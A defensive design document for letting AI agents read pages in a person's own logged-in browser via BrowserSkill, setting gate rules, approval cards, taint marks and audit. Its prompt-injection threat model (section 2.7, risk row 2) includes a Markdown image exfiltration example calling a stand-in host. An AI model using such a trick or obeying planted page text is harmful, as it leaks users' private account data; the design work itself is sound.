# Members in the person's own browser (D430)

Written 26 December 2026. Design only: no product code, and BrowserSkill was neither installed nor run. Decision of the maintainer, 26 December 2026 ("SÌ BrowserSkill come consigli tu"): members, first Jules and Mark, may work in the person's own real browser, with the person's logins, through [Tencent/BrowserSkill](https://github.com/Tencent/BrowserSkill). Only if the person switches it on (off by default), from their own session, after a clear warning, with an audit line for each use (one of the switches of "The person decides"); in a separate browser profile; read and export only at first; every send, payment, purchase or publish still goes to the person's approval card; credentials and security settings still go to the person.

## 1. What BrowserSkill is, as read

Read at commit `8ba0eb651c3582559f5ebfcd767a82e15b5973fb` of `main` (24 December 2026, version 0.7.1, 28 commits after the tag `cli-v0.7.1`). Every statement in this section comes from its files at that commit, not from a run. A release is pinned in slice S0, and what changed since this commit is read then.

**Licence.** `LICENSE` is the MIT licence, "Copyright (c) 2026 Tencent". FreeDuet would ship none of its code: the person installs it, as they install a browser.

**Parts.**

- `bsk`, a Rust command for Windows x64, macOS and Linux, which includes a background daemon.
- A browser extension for Chrome and Edge (Chromium 125 or later) and Firefox. Only Chrome and Edge are in this design.
- `bsk mcp`, an MCP server over stdio (`crates/bsk-cli/src/cli/mcp/`).
- A "skill" that `bsk install-skill` writes into an agent's own configuration directory.

**How they talk.** The CLI and the MCP server talk to the daemon over a local socket (a named pipe on Windows). The extension opens a WebSocket to the daemon on loopback, port 52800 by default. The daemon accepts a socket whose `Origin` has the form of an extension's (`ws.rs`, `origin_allowed`); a program that is not a browser can send that header. Local pairing is optional by default: an unpaired connection works and shows a warning (`docs/local-pairing.md`). `bsk daemon trust-local off` sets the daemon to require pairing (`cli/daemon.rs`, `LocalAuthMode::Required`). A remote mode with a server and a pairing link also exists; this design does not use it.

**Permissions of the extension** (`apps/extension/wxt.config.ts`, Chromium build): `debugger`, `scripting`, `tabs`, `tabGroups`, `windows`, `webNavigation`, `downloads`, `notifications`, `storage`, `alarms`, `idle`, `offscreen`, `activeTab`, and the host permission `<all_urls>`. `debugger` with `<all_urls>` is enough to read and change any page of the profile it is installed in. What limits it to the Agent Window is the extension's own code, not the browser.

**Permission model.** A task is a session with a window of its own, the Agent Window. The README says it "is not a separate account or security sandbox": it has the profile's logins. A tab of the person's is taken only by "borrow", which asks first; the person can switch that question off in the extension (`interaction-preferences.ts`: `confirmTabBorrow`, default on). The settings and commands read offer no read-only mode.

**Commands and MCP tools.** The daemon knows, among others, navigate, click, fill, press, select, drag, upload, download, evaluate (runs JavaScript in the page), network capture, request rules and request replay (replay sends a new request with the page's session, `apps/extension/PRIVACY.md`), recording and video (`crates/bsk-protocol/src/method.rs`). The MCP server has 11 tools (`bsk_session`, `bsk_page`, `bsk_inspect`, `bsk_interact`, `bsk_plan`, `bsk_tabs`, `bsk_assist`, `bsk_ledger`, `bsk_debug`, `bsk_video`, `bsk_record`) and an opt-in `bsk_recipe`. None is marked read-only in its annotations (`mcp/tools.rs`), and `bsk_inspect` shares a server with tools that act.

**What the reading returns.** `observe` gives the page as text. The code masks the value of password fields (`tools/observation.ts`, `tools/vom/`). Anything else the page shows is returned, a key or a recovery code shown as text included.

**Telemetry and network calls.** The README and the privacy policy state that there is no product telemetry. A search of the sources for HTTP and WebSocket clients found these uses: in the CLI, the update check and the remote mode; in the extension, the daemon connection, remote authorisation, request replay and local data URLs. This was a search, not an audit. The update is the important one:

- A daemon started in the background checks for a new release every 30 minutes and, while no session is active, **installs it and restarts itself** (README, "Updating"). `BSK_AUTO_UPDATE=off` switches the install off.
- The manifest and archives come first from a Tencent Cloud storage address in Shanghai, then from GitHub (`cli/update/sources.rs`).
- The archive is checked against a SHA-256 that the manifest itself carries. No signature check was found in `cli/update.rs`.

Extensions installed from a browser store are updated by the browser.

## 2. How it plugs into FreeDuet

### 2.1 Not through the model's own tools

A member's model is a locked-down `claude -p` whose only tools are those of FreeDuet's bridge (`openbot/agent-freeduet/freeduet/bridge/`), and each passes the server's gate ([THREAT_MODEL.md](../THREAT_MODEL.md), "Trust boundaries"). `bsk mcp` added to the CLI beside the bridge would be a path around the gate. So:

- The bridge does not change. The new tools are **server tools**, like `programs_*` ([programs-on-your-computer.md](programs-on-your-computer.md)), and reach the model as every other server tool does.
- This design gives the member no `bsk mcp`, no skill, no session id and no free argument to `bsk`, and it adds no shell.
- FreeDuet never runs `bsk install-skill` (it writes into an agent's configuration directory, which FreeDuet never opens) or `bsk doctor`. `bsk` itself also writes there: when its daemon starts and on `bsk session start`, it updates copies of its skill that are already installed in agents' folders (`skill_install/sync.rs`, `sync_installed_skills`). Nothing that must not happen may rest on the person never having installed it, and the helper does not look into those folders to find out.

**No switch turns this off** at the pinned commit: no environment variable, configuration key or flag was found for it. One path can be avoided: a session started with `--request-id` skips the sync (`cli/session.rs`, `dispatch`), so the helper starts sessions that way. That takes three steps: `bsk session request <id> --prepare`, without which the daemon answers that the request is not prepared; `bsk session start --request-id <id>`; then `bsk session request <id> --claim`, without which the daemon cancels the session after the deadline. The id is `<expiry in Unix milliseconds>:<UUID>`, with the expiry at most ten minutes ahead (`daemon/session_requests.rs`, `docs/recoverable-session-starts.md`). The sync at daemon start has no condition (`daemon/start.rs`, `serve`). So a condition of building the helper is that `bsk` cannot reach the person's agent folders:

- macOS and Linux: every `bsk` process gets a `HOME` of its own.
- Every platform: `HERMES_HOME`, `KIMI_CODE_HOME` and `DSH_HOME` are **set** to folders inside that private home. Unset is not enough: on Windows, without `HERMES_HOME`, the folder is under `%LOCALAPPDATA%` (`skill_install/harness.rs`, `hermes_home_for_user_home`).
- Windows: moving an environment variable does not move the home directory, because the `dirs` library that `bsk` uses (5.0.1) asks Windows for the profile folder. The helper is built for Windows only with one of the ways of open decision 10.

### 2.2 A helper on the person's computer

The browser is on the person's computer; the server runs in Docker, on the maintainer's layout inside WSL. A small helper on the person's computer polls the server for typed operations, as the programs helper does (D60): signed, leased once, with an expiry. It is a **separate helper with a secret of its own**, so switching on one function never widens the other. It runs `bsk` with a fixed argument list per operation, with no shell.

One difference from the programs helper has to be said: `bsk`'s daemon **does listen** on a loopback port. The helper therefore starts its own daemon with its own `BSK_HOME` and port, in the foreground, with `BSK_AUTO_UPDATE=off`, sets `trust-local off`, pairs one browser, pins that browser's instance id, and refuses to work if any of these is not so. Clients run with `BSK_AUTO_START=0`.

### 2.3 The operations of the first version

| Tool (`person-browser/...`) | What the helper runs | Effect at the gate | Card |
|---|---|---|---|
| `status` | `bsk browsers` | read | no |
| `open` (one `http` or `https` address) | if there is no session: `bsk session request <id> --prepare`, `bsk session start --request-id <id> --browser <pinned>`, `bsk session request <id> --claim`; then `bsk navigate` | write | **every time** |
| `read` | `bsk observe`, without hover probing | read | no |
| `export` (slice S5) | the loaded table or list, as CSV or JSON, saved in the member's own workspace | write | **every time** |
| `close` | `bsk session stop` | read | no |

Not offered: click, fill, press, select, drag, hover, scroll, upload, download, evaluate, dialog answers, tab borrow, request for help, network capture, request rules and replay, recipes, recording, video, screenshot, raw HTML, incognito, remote mode. A page that opens a native dialog ends the session.

### 2.4 The switch

`users.preferences.freeduetPersonBrowser`: a map from member id to `{ since, sites }`, one person and one member at a time, off by default, written the way Full access is (`freeduet/full-access.ts`): the generic preferences route refuses the key, only one route writes it, and a test reads the source to hold that. The route asks for the person's own session **at the computer** (`freeduet/at-the-computer.ts`) and `confirm: true` after the warning. `/api/person-browser/*` joins the refused routes of a remote session (`auth/remote-limits.ts`). Only Jules (`concierge`) and Mark (`marketer`) can be switched on at first. Turning it off refuses every new operation and asks the helper to stop its sessions and daemon.

`sites` is the list of web addresses the person typed when switching on. `open` outside the list is refused.

The warning, to be written in all twelve languages: the member will see the pages you are signed in to in that browser profile; what it reads goes to the model that runs the member and stays in the conversation; a page can carry text that tries to steer the member; opening a page can itself change something on a site; some sites' terms forbid automated use of an account and may restrict or close it; use a browser profile made for this, sign in there only to what the member needs, and never open FreeDuet in it.

**The separate profile.** The person creates it, installs the extension only there and signs in there again to the accounts they want. BrowserSkill can name a connected browser instance (`--browser`); it cannot show FreeDuet that the profile is separate. FreeDuet pins one instance and says in the warning what it cannot check.

### 2.5 How read and export only is enforced

By the server and the helper, not by the member's prompt:

1. The server has tools for the operations of section 2.3 and no others. A click has no tool to arrive through.
2. The wire format is a closed, strict type of those operations. The helper rejects anything else and builds each argument list itself; an address that is not `http` or `https` is rejected.
3. The server checks `open`: the address is in the person's site list; it is not loopback, a private or link-local range, or FreeDuet's own address.
4. After `open` and on each `read` and `export`, the helper reports the address of the top page **and of every frame whose text is in the reply or the file**. A top page outside the site list means the server drops it all, writes no file and ends the session; a frame outside the list is left out of the reply and of the file. This matters because BrowserSkill reaches frames of other sites, those in a separate process included (`chromium-cdp.ts`, `frame-graph.ts`). Whether `bsk observe` says which text came from which frame was not established. S0 checks it; `bsk extract`, which `export` uses, is checked there too. Where the frame cannot be told, the list governs the top page only, and S3 (for `export`, S5) does not start until the maintainer has accepted that or another way is found.

What this does **not** make true: that nothing changes on the site. Opening an address is a request with the person's cookies, the page's own scripts run, and a site may mark a message read, or act on a one-click link. That is why each `open` has a card showing the whole address.

Nor does it make the use allowed by the site. Acting with the person's logins, reading included, may break the terms of a site, social sites in particular, and the account may be restricted. Other sites' rules are not a setting ("The person decides"): the warning says it, no switch of FreeDuet lifts a site's rule, and a site whose terms forbid this use must not be put on the list. That rule is for whoever fills the list: FreeDuet does not check it. The condition on the live run in S3 covers the first live run only.

**The member computer's network rules do not cover this.** `openbot/agent-computer/src/egress.ts` filters the connections of a member's computer. The person's browser is outside it. The server can use `egressDecision` on the address it is asked to open, but it resolves names from its own side and sees no redirect or sub-resource in the browser. It is a check on the address, not a network boundary.

### 2.6 The gate and the cards

- A new prefix, `person-browser/`, is added to `alwaysAskReason` (`freeduet/always-ask.ts`) for `open` and `export`, as `programs/` is, before the line that treats a member's own computer apart. An `always_ask` outcome is not lifted by Full access in either setting (`approvals/service.ts` asks for Full access only when there is no such reason), is not answered by a saved rule, and offers no "Always allow". A team rule that hands the action over is stricter and still wins.
- The prefix must **not** enter `NOT_ACCOUNT_ACTIONS` (`approvals/policy.ts`), so the payment, credential and security words are read on the address: a match hands the page to the person instead of opening it. Some harmless pages (a billing report) will be caught. The words are a list, not a proof: a payment page whose address has none of them is opened after its ordinary card.
- `^person-browser\/` joins `NOT_FROM_HERE` (`approvals/remote-answer.ts`): a remote session can neither allow nor deny the card.
- With the operations of section 2.3, FreeDuet sends no click and no typed text to the person's browser, so it has no way there to press Send, Pay or Publish, or to type a password. What a visit does by itself is the limit of section 2.5.

**Later slices that act** (click, type) are not decided by D430 ("at first"). They need a new decision. The rule they would start from: every such operation has its own card naming the page and the control, bound to the page as it was read (as D425 does for a member's computer); fields marked as secret are refused; FreeDuet's own address stays refused, since a member clicking "Allow" in FreeDuet would approve its own action.

### 2.7 The rest of the member's powers, after a page is read

The card on `open` does not cover what a misled member does next with its other tools. Some of them need no card today: a command in its own computer, a page in its own browser, a new email to an address the person typed (D27), and everything Full access or a saved "Always allow" lifts. So a page read with the person's logins could leave through them.

**The reply is an exit too.** The app draws a member's Markdown with Streamdown, and `openbot/app/src/lib/markdown.tsx` replaces only links. Streamdown 2.6.0 allows images from any address by default, and the page's content policy (`openbot/app/index.html`) limits only frames. A reply that holds `![](https://elsewhere.example/?d=...)` would send `d` out the moment it is drawn, with no tool and no card. A chat channel may also fetch a link to show a preview of it.

The rule to build **before** any page reaches a model. Once a conversation has received text from the person's browser, it is marked, for the rest of that conversation and for every hand-off made from it. The mark also travels back: **an answer relayed from a marked conversation marks the conversation that receives it**. Otherwise Iris, in an unmarked conversation, could ask Jules for the table and get it back with no mark.

- Full access, saved "Always allow", the typed-address send and a routine's own switch do not apply.
- Every tool that writes or sends outside shows a card, and so do connector reads and navigation and page reads of the member's computer, although they are reads: an address or a search term can carry text out.
- In the app, nothing is loaded from an address outside FreeDuet for that conversation: no remote image, including one in a generated component; a link is shown as plain text with its whole address; a page or picture file made there is downloaded, not previewed. Test: `openbot/app/tests/person-browser-no-remote-content.test.tsx`.
- No text and no drawn component of it is sent to a chat channel (today `answer` in `delivery/opentag-agent.ts` returns `components` to the chat), and no text in a notification; a fixed sentence with no link says to open FreeDuet. That holds for approval cards too, which today post the action's arguments to the chat (`delivery/opentag-agent.ts`, `approvalCard`): no card detail goes to a channel, and a channel answer to one of its cards may only refuse (today `decideFromCard` accepts an allow). Test, for the text, the drawn components, the card and the answer: `openbot/server/tests/person-browser-channel-text.integration.test.ts`.
- An automatic memory run does not run over it, so its page text is not copied into memory by itself.
- A later change of engine, and the server's own short model jobs on it (titles, routing, summaries), stay on the engines allowed for this feature (open decision 4), so the history does not go to a free engine.

The mark is kept by the server, never by the model, and is set before the text is handed over.

An exported file holds page text outside any conversation, and a member's computer is not one person's: a public member's computer is shared with every signed-in person (`agents/computer-access.ts`, `canUseComputer`), the members of the shipped package are public (`tenant-package.ts`), and with no supervisor every member shares one computer (`computer/provider.ts`). So `export` is **refused** unless the computer belongs to that member alone (isolation `per-bot`) and the installation has one person's account. Refusing is safer than spreading the mark to everyone who reaches the computer: a mark only holds back a member's tools, and another person could still open the file and read what the first one's logins showed.

Where `export` is allowed, the first one also marks **the member's computer**: every conversation of that member is marked from then on, until the person, in their own session, clears the files and the mark. While the computer carries the mark, any other person is refused it, so an account added later does not reach the files.

This needs new code in the gate and the app: today `alwaysAskReason` and `decideAction` hold a read to such a card only for programs. What the mark does not follow: text the member wrote into a note or a shared file and that another member reads, a process already running on the member's computer when a file is exported, and what the person copies or clicks themselves.

### 2.8 Runs nobody watches

The rule of programs applies (`programs/own-turn.ts`, which reuses `settings-in-chat/own-turn.ts`): a routine, a trigger, a check-in, background research, a memory run, a remote session, the forward hop of a hand-off, an untraced hand-off and a turn from the microphone are refused before any card. A message from a chat channel counts as the person's own turn there (`settings-in-chat/own-turn.ts`), and its card can be allowed from that chat (`delivery/opentag-agent.ts`, `decideFromCard`). For this feature both are **refused at first**: a turn that came from a channel gets no `person-browser/` tool call, and a channel answer cannot allow one of its cards (it can refuse it). The server needs a mark of its own for a channel turn (slice S1). `person-browser/` tools are never liftable by the routine switch (D408). A routine could only use the browser through a switch of its own, which D430 does not give and this design does not build. One effect to know: Iris cannot hand a browser task to Jules or Mark; the person writes to them directly.

### 2.9 Audit

One row for each operation, with new event types of the `person_browser.` family added to `auditEventTypes` (`server/src/audit.ts`): the person, the member, the operation, the site and path **without the query string**, the outcome (requested, succeeded, refused, failed, uncertain) and the length of what came back. No page text. The requested row is written before the operation is queued, and a failed write refuses the operation. Switching on or off writes `configuration.changed`. Rows live as long as the audit trail keeps them, under its retention. The approval card and its stored action hold the whole address. A lost answer is uncertain, never repeated blind (D424).

BrowserSkill has its own operation audit, off by default, kept by the daemon; the person may switch it on in the extension as a second record.

## 3. Risks and mitigations

| # | Risk | Mitigation | What is left |
|---|---|---|---|
| 1 | The member acts, or reads, with the person's accounts | Off by default; per member; a separate profile; a site list; no click or type; a card for each page | A site acts on a visit; the person signs in to more than needed |
| 2 | A page steers the member (prompt injection), and data leaves through a tool, a reply or a file | The rule of section 2.7; the server's untrusted-content notice on what is returned | A member can still be misled in what it answers; copied text outlives the mark |
| 3 | Private page text leaves the computer | It goes to the member's model. Open decision 4: subscription logins only | The provider receives it; it stays in the conversation |
| 4 | The extension can read and change any page of its profile, and its store version updates by itself | Install it only in the separate profile; helper pins the version it was checked with and stops on another | A bad release has that whole profile |
| 5 | `bsk` replaces its own program from a manifest that carries its own checksum | `BSK_AUTO_UPDATE=off`; a pinned release; the helper refuses another version | The person can update it by hand; the check for a new release may still call out (S0) |
| 6 | Another program on the computer, or a member's container that reaches loopback, poses as the browser or drives the daemon | Pairing required; one pinned instance; own `BSK_HOME` and port | A program running as the person can drive `bsk` with or without FreeDuet; container reach was not tried |
| 7 | A redirect or a frame leads to another site, the home network or FreeDuet itself | Site list, address check, check of the top page and of each frame before text reaches the model (S0); FreeDuet never opened in that profile | The request has already been made; sub-resources are not filtered |
| 8 | Secrets shown on a page are read | Password fields are masked by BrowserSkill; the server masks what looks like a key or a token before the member gets it (new code) | A code or key that does not look like one |
| 9 | Jules and Mark already read the open web, where hostile text arrives | Section 2.7 applies to the whole conversation; the site list | The same text could reach them before the switch is used |
| 10 | A site's terms forbid this use of the account | Each listed site's terms read before the first live run, and a site that forbids this use left off; said in the warning | The account can be restricted |

## 4. Slices, in order

Each is one small pull request. S1 to S5 change approvals or stored data and each needs an independent review.

| Slice | What | Done when |
|---|---|---|
| S0 | A trial by hand on the person's computer with a pinned release, no FreeDuet code: pairing required, instance pinned, `observe` output and masking, `navigate` from the CLI without a shared-control context, auto-update off and what is still called; that `bsk` cannot reach the person's agent folders, on Windows by the way chosen in open decision 10; whether `observe` and `extract` give each frame's origin | Results written under "Built so far" |
| S1 | The gate: the `person-browser/` prefix, always-ask on `open`, the safety words, remote refusal, own-turn refusal, channel refusal, audit types, the switch and its route. Fake broker, no helper | Tests through the real gate fail without it, Full access and a routine switch included |
| S2 | The mark of section 2.7 | Tests through the real gate: after a read, a Full access command, a typed-address email, a tool with a saved "Always allow", a tool in a hand-off made from the conversation, a connector read, and a tool in the conversation that received the relayed answer of a marked one (the hand-off asked from an unmarked conversation of another member) each show a card; the two tests named in section 2.7 for the app and the channels; a memory run and a free engine get none of the history |
| S3 | Broker and helper: `status`, `open`, `read`, `close`, site, address and frame checks; a home of its own for `bsk`; the server masks what looks like a key or token before the member gets it | Tests with a fake `bsk`, one of them that `bsk` is run with its own home and with `HERMES_HOME`, `KIMI_CODE_HOME` and `DSH_HOME` set inside it; `openbot/server/tests/person-browser-secret-masking.test.ts` (keys built at run time); then a live run, made only after the terms of each listed site have been read and the sites that forbid this use left off |
| S4 | The settings screen, the warning in twelve languages, "off now", the prompts of Jules and Mark | Checked at desktop and phone width; team evals: new cases for both, hostile page included, and the existing Jules and Mark cases |
| S5 | `export`, with its card, the same masking and the mark on the member's computer | A loaded table saved as a file, with its coverage said; refused, with no file, when the top page is outside the list; outside frames left out of the file; refused when the computer is shared or a second account exists; an account added later is refused the marked computer; a new conversation of that member shows a card before the file can be sent |

## 5. Open decisions

| # | Decision | Options | Recommendation | Reason |
|---|---|---|---|---|
| 1 | Card for opening a page | each page; once per site per conversation | each page | A visit can act; a looser rule can come after live runs |
| 2 | Site list | required; any public site | required | Limits what a steered member can reach with logins |
| 3 | The mark of section 2.7 | build it first; warn only | build it first | Without it the card rule is bypassed through other tools |
| 4 | Engines | subscription logins only; any engine of the member | subscription logins only | Free providers may keep what they are sent (D101) |
| 5 | Hand-off from Iris | refused; allowed when traced to the person's typed message | refused at first | Same rule as programs; less to get wrong |
| 6 | Extension | from the store; a build loaded by hand | store, with a version check | A hand-loaded build gets no security fixes |
| 7 | Scrolling to load more | no; yes | no at first | Scrolling runs the site's scripts and can mark items as seen |
| 8 | Chat channels | turns and allows refused; allowed as in the app | refused at first | A card answered in a chat is weaker than one at the computer |
| 9 | How sites whose terms forbid automated use are kept off the list | read each listed site's terms before the first live run; also a fixed refusal of known sites built into FreeDuet | read before the first live run | Other sites' rules are not a setting, and a built-in list goes out of date |
| 10 | How `bsk` is kept from the agent folders on Windows | a separate Windows account that runs `bsk` and the helper (needs no change to the release; not tried); `bsk`'s Linux build in WSL with its own `HOME` (needs no change to the release; not tried: the Windows browser must reach a daemon on 127.0.0.1 inside WSL through WSL's localhost forwarding, the pairing link must name 127.0.0.1 (`local-credentials.ts`), and the daemon would sit beside the member containers, risk 6); a switch asked of the BrowserSkill project, and Windows waits for it | the separate account | It needs no change to the release and keeps the daemon away from the member containers' side. It adds setup. For both of the first two, S0 checks that the browser pairs. Without one of these D430 does not work on Windows, the maintainer's own system |

## 6. Not verified

Nothing here was run: BrowserSkill, its pairing, its masking and its update switch are as its files describe them. The extension's code was read in parts, not line by line. Whether a paired daemon refuses an impostor in every case, and whether a member's container can reach the port, were not tried. No FreeDuet test was run: this change is documents only. Where this page says what FreeDuet does today, it was read from the files named.

## Built so far

Nothing. This is the design.
